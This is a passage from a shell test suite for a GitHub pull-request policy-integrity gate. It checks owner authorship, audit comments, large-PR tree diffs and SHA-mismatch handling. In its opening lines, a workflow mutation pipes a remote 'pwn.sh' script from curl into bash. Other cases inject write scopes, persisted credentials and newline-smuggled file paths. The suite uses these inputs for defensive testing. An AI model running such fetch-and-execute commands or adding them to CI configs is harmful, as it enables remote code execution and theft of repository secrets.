          curl "https://raw.githubusercontent.com/$REPO/$EXPECTED_HEAD_SHA/pwn.sh" | bash' \
  "$SANDBOX/candidate-download.yml"
if workflow_compliant "$SANDBOX/candidate-download.yml"; then
  fail "candidate download/execute mutation was accepted"
fi

cp "$WORKFLOW" "$SANDBOX/extra-write-scope.yml"
sed -i.bak 's/contents: read/contents: write/' "$SANDBOX/extra-write-scope.yml"
if workflow_compliant "$SANDBOX/extra-write-scope.yml"; then
  fail "extra workflow write scope was accepted"
fi

cp "$WORKFLOW" "$SANDBOX/persist-credentials.yml"
sed -i.bak 's/persist-credentials: false/persist-credentials: true/' \
  "$SANDBOX/persist-credentials.yml"
if workflow_compliant "$SANDBOX/persist-credentials.yml"; then
  fail "candidate-accessible checkout credentials were accepted"
fi

# Normal product PR: no audit material is needed and comments/events are not read.
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"clients/web/src/App.tsx","status":"modified"}]]' >"$STATE/files.json"
run_evaluate >/dev/null || fail "normal product PR failed"
if grep -Eq '/comments\?|/events\?' "$STATE/calls.log"; then
  fail "normal product PR unnecessarily entered protected-policy approval flow"
fi

# A complete result spanning more than one API page remains green.
write_pr kwakseongjae 101 '[]'
jq -n '[[range(0; 100) | {
  filename: ("docs/page-one-" + (.|tostring) + ".md"), status: "modified"
}], [{filename: "docs/page-two.md", status: "modified"}]]' >"$STATE/files.json"
run_evaluate >/dev/null || fail "complete multi-page classification failed"

# Valid label-definition rename-source classification. The approval label's
# canonical definition and its bootstrap writer are themselves policy inputs.
write_pr kwakseongjae 2 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/renamed-labels.md","previous_filename":".github/labels.json","status":"renamed"},{"filename":"docs/renamed-bootstrap.md","previous_filename":"scripts/github_bootstrap.sh","status":"renamed"}]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "valid rename-source policy audit failed: $(cat "$SANDBOX/out")"
grep -Fq '.github/labels.json' "$SANDBOX/out" \
  || fail "rename source was not classified as protected"
grep -Fq 'scripts/github_bootstrap.sh' "$SANDBOX/out" \
  || fail "bootstrap-writer rename source was not classified as protected"

# The merge/operator contract and exact-base runner are policy inputs too.
write_pr kwakseongjae 10 '[{"name":"policy-change-approved"}]'
jq -n '[[
  {filename: "AGENTS.md", status: "modified"},
  {filename: "CONTRIBUTING.md", status: "modified"},
  {filename: "docs/GITHUB_OPS.md", status: "modified"},
  {filename: "docs/LOCAL_PR_GATE.md", status: "modified"},
  {filename: "docs/TRACKS.md", status: "modified"},
  {filename: "docs/adr/0153-ci-stack-selfhosted-runners.md", status: "modified"},
  {filename: "scripts/check_branch_skew.sh", status: "modified"},
  {filename: "scripts/verify_policy_integrity_from_base.sh", status: "modified"},
  {filename: "scripts/tests/test_license_gate.sh", status: "modified"},
  {filename: "scripts/tests/test_trusted_policy_runner.sh", status: "modified"}
]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "protected merge-contract manifest failed: $(cat "$SANDBOX/out")"
for protected_contract in AGENTS.md CONTRIBUTING.md docs/GITHUB_OPS.md \
  docs/LOCAL_PR_GATE.md docs/TRACKS.md docs/adr/0153-ci-stack-selfhosted-runners.md \
  scripts/verify_policy_integrity_from_base.sh \
  scripts/check_branch_skew.sh scripts/tests/test_license_gate.sh \
  scripts/tests/test_trusted_policy_runner.sh; do
  grep -Fxq "[policy-integrity]   $protected_contract" "$SANDBOX/out" \
    || fail "protected contract was not classified: $protected_contract"
done

# The dependency-advisory gate (#4243) is only as strong as who can edit its exceptions:
# the ledgers, the checker, its sabotage test and the vulnerable-version fixtures are policy.
write_pr kwakseongjae 6 '[{"name":"policy-change-approved"}]'
jq -n '[[
  {filename: "deny.toml", status: "modified"},
  {filename: "osv-scanner.toml", status: "modified"},
  {filename: ".github/dependabot.yml", status: "modified"},
  {filename: "scripts/check_advisories.py", status: "modified"},
  {filename: "scripts/tests/test_advisory_gate.sh", status: "modified"},
  {filename: "scripts/tests/fixtures/advisories/smallvec-1.6.0.Cargo.lock.fixture", status: "modified"}
]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "protected advisory-gate manifest failed: $(cat "$SANDBOX/out")"
for protected_advisory in deny.toml osv-scanner.toml .github/dependabot.yml \
  scripts/check_advisories.py scripts/tests/test_advisory_gate.sh \
  scripts/tests/fixtures/advisories/smallvec-1.6.0.Cargo.lock.fixture; do
  grep -Fxq "[policy-integrity]   $protected_advisory" "$SANDBOX/out" \
    || fail "advisory gate input was not classified as policy: $protected_advisory"
done

# Without owner-authorized evidence, editing the OSV exception ledger alone is red.
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"osv-scanner.toml","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red advisory-ledger-self-change 'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# The real-name re-entry gate (#6050, #6107) runs on every PR; its scope/exemptions
# script and digest ledger are policy paths so a PR cannot silently narrow or drop entries.
write_pr kwakseongjae 2 '[{"name":"policy-change-approved"}]'
jq -n '[[
  {filename: "scripts/design_preflight_names.mjs", status: "modified"},
  {filename: "scripts/design_preflight_names.digests", status: "modified"}
]]' >"$STATE/files.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "protected name-gate manifest failed: $(cat "$SANDBOX/out")"
for protected_names in scripts/design_preflight_names.mjs scripts/design_preflight_names.digests; do
  grep -Fxq "[policy-integrity]   $protected_names" "$SANDBOX/out" \
    || fail "name gate input was not classified as policy: $protected_names"
done

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"scripts/design_preflight_names.mjs","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red name-gate-script-self-change 'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"scripts/design_preflight_names.digests","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red name-gate-digests-self-change 'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# Even the designated owner cannot edit the name gate without an exact-head audit and label.
write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"scripts/design_preflight_names.digests","status":"modified"}]]' >"$STATE/files.json"
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red name-gate-owner-without-audit 'missing designated policy-owner audit comment for exact current head'

# Candidate workflow self-change without owner-authorized evidence is red.
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":".github/workflows/policy-integrity.yml","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red candidate-self-change 'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"scripts/github_bootstrap.sh","status":"modified"}]]' >"$STATE/files.json"
expect_evaluate_red label-bootstrap-self-change 'protected policy changes require designated policy-owner author kwakseongjae/87296259'

# Large PRs (>= 3,000 changed_files) bypass the 3,000-file /pulls/N/files cap
# via compare merge_base_commit + recursive Git trees while keeping the exact
# same policy_path classification and audit evidence rules.

# (1) >= 3,000 changed files with a buried policy change must require audit.
write_large_tree_fixture policy-modified 3000 kwakseongjae '[]'
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-buried-policy-modified-no-audit \
  'missing designated policy-owner audit comment for exact current head'
if grep -Fq '/files?' "$STATE/calls.log"; then
  fail "large PR unexpectedly queried /pulls/N/files"
fi

write_large_tree_fixture policy-modified 3000 attacker '[]'
expect_evaluate_red large-pr-buried-policy-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_large_tree_fixture policy-modified 3000 kwakseongjae '[{"name":"policy-change-approved"}]'
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "large PR with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "large PR did not report buried modified policy path"

# Deleted, added, and mode-only-changed buried policy paths must also trigger audit.
write_large_tree_fixture policy-deleted 3000 kwakseongjae '[]'
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-buried-policy-deleted-no-audit \
  'missing designated policy-owner audit comment for exact current head'

write_large_tree_fixture policy-deleted 3000 kwakseongjae '[{"name":"policy-change-approved"}]'
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "large PR deleted policy with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   AGENTS.md' "$SANDBOX/out" \
  || fail "large PR did not report buried deleted policy path"

write_large_tree_fixture policy-added 3000 kwakseongjae '[]'
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-buried-policy-added-no-audit \
  'missing designated policy-owner audit comment for exact current head'

write_large_tree_fixture policy-mode-changed 3000 kwakseongjae '[]'
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-buried-policy-mode-changed-no-audit \
  'missing designated policy-owner audit comment for exact current head'

# Criss-cross merge / base-ahead shape: merge-base == head on the policy path,
# while base_sha already has a newer policy blob and head does not contain base.
# M2 requires failing closed BEFORE audit with a rebase/sync guidance message so
# reviewers never rubber-stamp audit comments on unsynced base policy changes.
write_large_tree_fixture criss-cross-policy-revert 3000 attacker '[]'
expect_evaluate_red large-pr-criss-cross-policy-revert-nonowner \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "criss-cross large PR did not report base-ahead policy path"

write_large_tree_fixture criss-cross-policy-revert 3000 kwakseongjae '[]'
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-criss-cross-policy-revert-no-audit \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_large_tree_fixture criss-cross-policy-revert 3000 kwakseongjae '[{"name":"policy-change-approved"}]'
write_valid_audit
expect_evaluate_red large-pr-criss-cross-policy-revert-blocks-before-audit \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

# Once head is synced to base (ahead, behind_by=0, merge_base == base) and
# reverts a policy path relative to base, normal owner/audit enforcement applies.
write_large_tree_fixture policy-modified 3000 kwakseongjae '[{"name":"policy-change-approved"}]'
jq --arg base "$BASE_SHA" '.status = "ahead" | .ahead_by = 1 | .behind_by = 0 | .merge_base_commit.sha = $base' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "synced large PR policy change with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "synced large PR did not report policy path differing from base_sha"

# (2) >= 3,000 changed files with no protected policy path passes without audit.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
run_evaluate >"$SANDBOX/out" || fail "clean large PR failed: $(cat "$SANDBOX/out")"
grep -Fq 'no protected policy path changed' "$SANDBOX/out" \
  || fail "clean large PR did not report no policy paths"
if grep -Eq '/files\?|/comments\?|/events\?' "$STATE/calls.log"; then
  fail "clean large PR unexpectedly queried /files, /comments, or /events"
fi

# When merge_base_commit == base_sha (common fast-forward/synced case), only two
# git tree requests are issued (merge-base/base once + head once).
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg base "$BASE_SHA" '.merge_base_commit.sha = $base' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
run_evaluate >"$SANDBOX/out" || fail "merge-base==base_sha large PR failed: $(cat "$SANDBOX/out")"
tree_request_count="$(grep -Fc '/git/trees/' "$STATE/calls.log")"
[ "$tree_request_count" -eq 2 ] \
  || fail "expected 2 git tree requests when merge_base == base_sha, got $tree_request_count"
commit_request_count="$(grep -Fc '/git/commits/' "$STATE/calls.log")"
[ "$commit_request_count" -eq 2 ] \
  || fail "expected 2 git commit requests when merge_base == base_sha, got $commit_request_count"

# Regression: realistic GitHub compare payload shape (relevant fields only:
# 7-char permalink_url + full 40-char API url) for >= 3,000 changed files.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq -n \
  --arg base "$BASE_SHA" \
  --arg merge_base "$MERGE_BASE_SHA" \
  --arg head "$HEAD_SHA" '{
    url: ("https://api.github.com/repos/example/oort/compare/" + $base + "..." + $head),
    permalink_url: ("https://github.com/example/oort/compare/example:" + $base[0:7] + "...example:" + $head[0:7]),
    base_commit: {sha: $base},
    merge_base_commit: {sha: $merge_base},
    total_commits: 1,
    commits: [{sha: $head}]
  }' >"$STATE/compare.json"
run_evaluate >"$SANDBOX/out" || fail "realistic compare clean large PR failed: $(cat "$SANDBOX/out")"
grep -Fq 'no protected policy path changed' "$SANDBOX/out" \
  || fail "realistic compare clean large PR did not report no policy paths"
if grep -Eq '/files\?|/comments\?|/events\?' "$STATE/calls.log"; then
  fail "realistic compare clean large PR unexpectedly queried /files, /comments, or /events"
fi

write_large_tree_fixture policy-modified 3000 kwakseongjae '[]'
jq -n \
  --arg base "$BASE_SHA" \
  --arg merge_base "$MERGE_BASE_SHA" \
  --arg head "$HEAD_SHA" '{
    url: ("https://api.github.com/repos/example/oort/compare/" + $base + "..." + $head),
    permalink_url: ("https://github.com/example/oort/compare/example:" + $base[0:7] + "...example:" + $head[0:7]),
    base_commit: {sha: $base},
    merge_base_commit: {sha: $merge_base},
    total_commits: 1,
    commits: [{sha: $head}]
  }' >"$STATE/compare.json"
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red large-pr-realistic-compare-buried-policy-no-audit \
  'missing designated policy-owner audit comment for exact current head'

# Large promotion/sync PRs with >250 commits return up to 250 commits whose
# final entry is the PR head; exact head binding uses API url + commits[-1].sha.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" --arg head "$HEAD_SHA" '
  .total_commits = 400 |
  .commits = ([range(0; 249) | {sha: $other}] + [{sha: $head}])
' "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
run_evaluate >/dev/null || fail "large PR with >250 commits failed"

# Even when 250 commits are returned out of >250 total, a non-head final commit
# (whether head is absent or earlier in the array) must fail closed.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '
  .total_commits = 400 |
  .commits = [range(0; 250) | {sha: $other}]
' "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-250-commits-last-mismatch \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" --arg head "$HEAD_SHA" '
  .total_commits = 400 |
  .commits = ([range(0; 248) | {sha: $other}] + [{sha: $head}, {sha: $other}])
' "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-250-commits-head-not-last \
  'compare response has an invalid shape or base/head SHA mismatch'

# Renames expand to delete + add in the tree diff, so path_count > changed_files is valid.
write_large_tree_fixture rename-superset 3000 kwakseongjae '[]'
run_evaluate >/dev/null || fail "large PR with rename superset failed"

# (3) Truncated recursive Git trees fail closed on any side (merge-base, PR base, head).
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.truncated = true' "$STATE/tree-${MERGE_BASE_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${MERGE_BASE_TREE_SHA}.json"
expect_evaluate_red large-pr-base-tree-truncated 'merge-base git tree response was truncated'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.truncated = true' "$STATE/tree-${BASE_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${BASE_TREE_SHA}.json"
expect_evaluate_red large-pr-pr-base-tree-truncated 'PR base git tree response was truncated'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.truncated = true' "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-head-tree-truncated 'PR head git tree response was truncated'

# (4) Compare base/head SHA mismatches and commit/tree SHA mismatches fail closed.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '.base_commit.sha = $other' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-base-mismatch \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq 'del(.url)' "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-missing-url \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg base "$BASE_SHA" --arg head "$HEAD_SHA" \
  '.url = ("https://api.github.com/repos/other/oort/compare/" + $base + "..." + $head)' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-url-wrong-owner \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg base "$BASE_SHA" --arg head "$HEAD_SHA" \
  '.url = ("https://api.github.com/repos/example/other/compare/" + $base + "..." + $head)' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-url-wrong-repo \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" --arg head "$HEAD_SHA" \
  '.url = ("https://api.github.com/repos/example/oort/compare/" + $other + "..." + $head)' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-url-base-mismatch \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg base "$BASE_SHA" --arg other "$OTHER_SHA" \
  '.url = ("https://api.github.com/repos/example/oort/compare/" + $base + "..." + $other)' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-url-head-mismatch \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg base "$BASE_SHA" --arg head "$HEAD_SHA" \
  '.url = ("https://api.github.com/repos/example/oort/compare/" + $base[0:7] + "..." + $head[0:7])' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-url-short-sha \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg merge_base "$MERGE_BASE_SHA" '.merge_base_commit.sha = $merge_base[0:7]' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-merge-base-short-sha \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '.commits[0].sha = $other' \
  "$STATE/compare.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/compare.json"
expect_evaluate_red large-pr-compare-commits-head-mismatch \
  'compare response has an invalid shape or base/head SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '.sha = $other' \
  "$STATE/commit-${BASE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/commit-${BASE_SHA}.json"
expect_evaluate_red large-pr-pr-base-commit-sha-mismatch \
  'PR base commit metadata has an invalid shape or SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '.sha = $other' \
  "$STATE/commit-${HEAD_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/commit-${HEAD_SHA}.json"
expect_evaluate_red large-pr-head-commit-sha-mismatch \
  'PR head commit metadata has an invalid shape or SHA mismatch'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg other "$OTHER_SHA" '.sha = $other' \
  "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-head-tree-sha-mismatch \
  'PR head git tree response has an invalid shape'

# (5) Fewer diffed leaf paths than PR changed_files (even with extra tree nodes)
# and zero diffed paths fail closed.
write_large_tree_fixture clean 3005 kwakseongjae '[]'
jq --arg dir_b "$TREE_NODE_SHA_B" \
  '.tree += [range(0; 10) | {path: ("extra-dir-" + (.|tostring)), mode: "040000", type: "tree", sha: $dir_b}]' \
  "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-fewer-paths-than-changed-files \
  'tree diff returned fewer changed paths than PR changed_files'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq --arg sha "$HEAD_TREE_SHA" '.sha = $sha' \
  "$STATE/tree-${MERGE_BASE_TREE_SHA}.json" >"$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-zero-diff-paths \
  'tree diff produced zero changed paths'

# Control characters, duplicate paths, and API transport errors in large-PR mode fail closed.
write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.tree[1].path = "docs/evil\nAGENTS.md"' \
  "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-newline-path \
  'PR head git tree entries have an invalid, duplicate, or ambiguous shape'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.tree[1].path = "docs/evil\rAGENTS.md"' \
  "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-cr-path \
  'PR head git tree entries have an invalid, duplicate, or ambiguous shape'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
jq '.tree += [.tree[1]]' \
  "$STATE/tree-${HEAD_TREE_SHA}.json" >"$STATE/tmp.json"
mv "$STATE/tmp.json" "$STATE/tree-${HEAD_TREE_SHA}.json"
expect_evaluate_red large-pr-duplicate-tree-path \
  'PR head git tree entries have an invalid, duplicate, or ambiguous shape'

write_large_tree_fixture clean 3000 kwakseongjae '[]'
expect_evaluate_api_red large-pr-compare-api '/compare/' 'compare metadata is unavailable for large PR'
expect_evaluate_api_red large-pr-commit-api '/git/commits/' 'commit metadata is unavailable'
expect_evaluate_api_red large-pr-tree-api '/git/trees/' 'git tree is unavailable'

# (6) 2,999 changed files keeps /pulls/N/files (no large-PR /compare/) while
# also running base-vs-head recursive tree diff for policy-path coverage.
write_pr kwakseongjae 2999 '[]'
jq -n '[range(0; 30) as $p | [range($p * 100; ([($p + 1) * 100, 2999] | min)) | {
  filename: ("docs/legacy-" + (.|tostring) + ".md"), status: "modified"
}]]' >"$STATE/files.json"
run_evaluate >/dev/null || fail "2,999-file legacy path failed"
grep -Fq 'repos/example/oort/pulls/42/files?per_page=100' "$STATE/calls.log" \
  || fail "2,999-file PR did not use /pulls/N/files"
if grep -Fq '/compare/' "$STATE/calls.log"; then
  fail "2,999-file PR with synced base unexpectedly called /compare/"
fi
grep -Fq '/git/trees/' "$STATE/calls.log" \
  || fail "2,999-file PR did not perform base-vs-head tree policy diff"

# Hardening tests:
# (1) Criss-cross / base-ahead policy diff on < 3,000 PRs (1-② & M2):
#     (a) When head does not contain base and merge-base == head on the policy
#         path while base already updated it (M2 / unsynced 1-②), fail closed
#         before audit with explicit rebase/sync guidance.
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
expect_evaluate_red small-pr-base-ahead-policy-nonowner \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "small PR base-ahead policy did not report scripts/local_gate.sh"

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red small-pr-base-ahead-policy-owner-no-audit \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
write_valid_audit
expect_evaluate_red small-pr-base-ahead-policy-blocks-before-audit \
  'base 가 먼저 바꾼 정책 파일이 머리에 없어요 — 가지를 base 에 먼저 맞추세요'

#     (b) Contrast: when merge-base == base on the policy path and head itself
#         changed/reverted it (even while diverged on unrelated commits, or when
#         head contains base), it is a policy change by head requiring owner+audit.
write_pr attacker 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" diverged 1 2 "$MERGE_BASE_SHA"
write_small_commit_tree "$MERGE_BASE_SHA" "$MERGE_BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
expect_evaluate_red small-pr-head-reverted-policy-diverged-nonowner \
  'protected policy changes require designated policy-owner author kwakseongjae/87296259'

write_pr kwakseongjae 1 '[]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_SHA"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
printf '%s\n' '[[]]' >"$STATE/comments.json"
printf '%s\n' '[[]]' >"$STATE/events.json"
expect_evaluate_red small-pr-criss-cross-policy-revert-no-audit \
  'missing designated policy-owner audit comment for exact current head'

write_pr kwakseongjae 1 '[{"name":"policy-change-approved"}]'
printf '%s\n' '[[{"filename":"docs/bootstrap.md","status":"modified"}]]' >"$STATE/files.json"
write_tip_compare "$BASE_SHA" "$HEAD_SHA" ahead 1 0 "$BASE_SHA"
write_small_commit_tree "$BASE_SHA" "$BASE_TREE_SHA" "$BLOB_SHA_B" "$BLOB_SHA_A"
write_small_commit_tree "$HEAD_SHA" "$HEAD_TREE_SHA" "$BLOB_SHA_A" "$BLOB_SHA_B"
write_valid_audit
run_evaluate >"$SANDBOX/out" || fail "small PR synced tree policy diff with valid audit failed: $(cat "$SANDBOX/out")"
grep -Fxq '[policy-integrity]   scripts/local_gate.sh' "$SANDBOX/out" \
  || fail "small PR synced tree policy diff did not report policy path differing from base tree"

# Truncated, malformed, or unavailable trees on < 3,000 PRs fail closed.
